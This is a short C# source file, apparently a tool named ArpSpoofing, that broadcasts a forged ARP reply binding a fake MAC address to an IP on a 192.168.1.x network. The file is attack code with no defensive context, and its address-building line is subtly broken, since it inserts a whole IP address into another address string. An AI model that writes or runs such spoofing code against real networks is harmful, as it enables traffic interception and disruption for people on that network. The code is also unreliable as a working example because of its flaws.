using PacketDotNet;
using SharpPcap;
using System;
using System.Net;
using System.Net.NetworkInformation;


namespace ArpSpoofing
{
    internal class Arp
    {
       public  static void SendArpReply(IPAddress ip)
        {
            var devices = CaptureDeviceList.Instance;
            var device = devices[5]; // choose correct NIC

            device.Open();

            var fakeMac = PhysicalAddress.Parse("AABBCCDDEEFF");
            var fakeIp = IPAddress.Parse($"192.168.1.{ip}");

            var ethernet = new EthernetPacket(
                fakeMac,
                PhysicalAddress.Parse("FFFFFFFFFFFF"),
                EthernetType.Arp
            );

            var arp = new ArpPacket(
                ArpOperation.Response,
                fakeMac,
                fakeIp,
                PhysicalAddress.Parse("FFFFFFFFFFFF"),
                fakeIp
            );

            ethernet.PayloadPacket = arp;
            device.SendPacket(ethernet);

            device.Close();
        }
    }
}
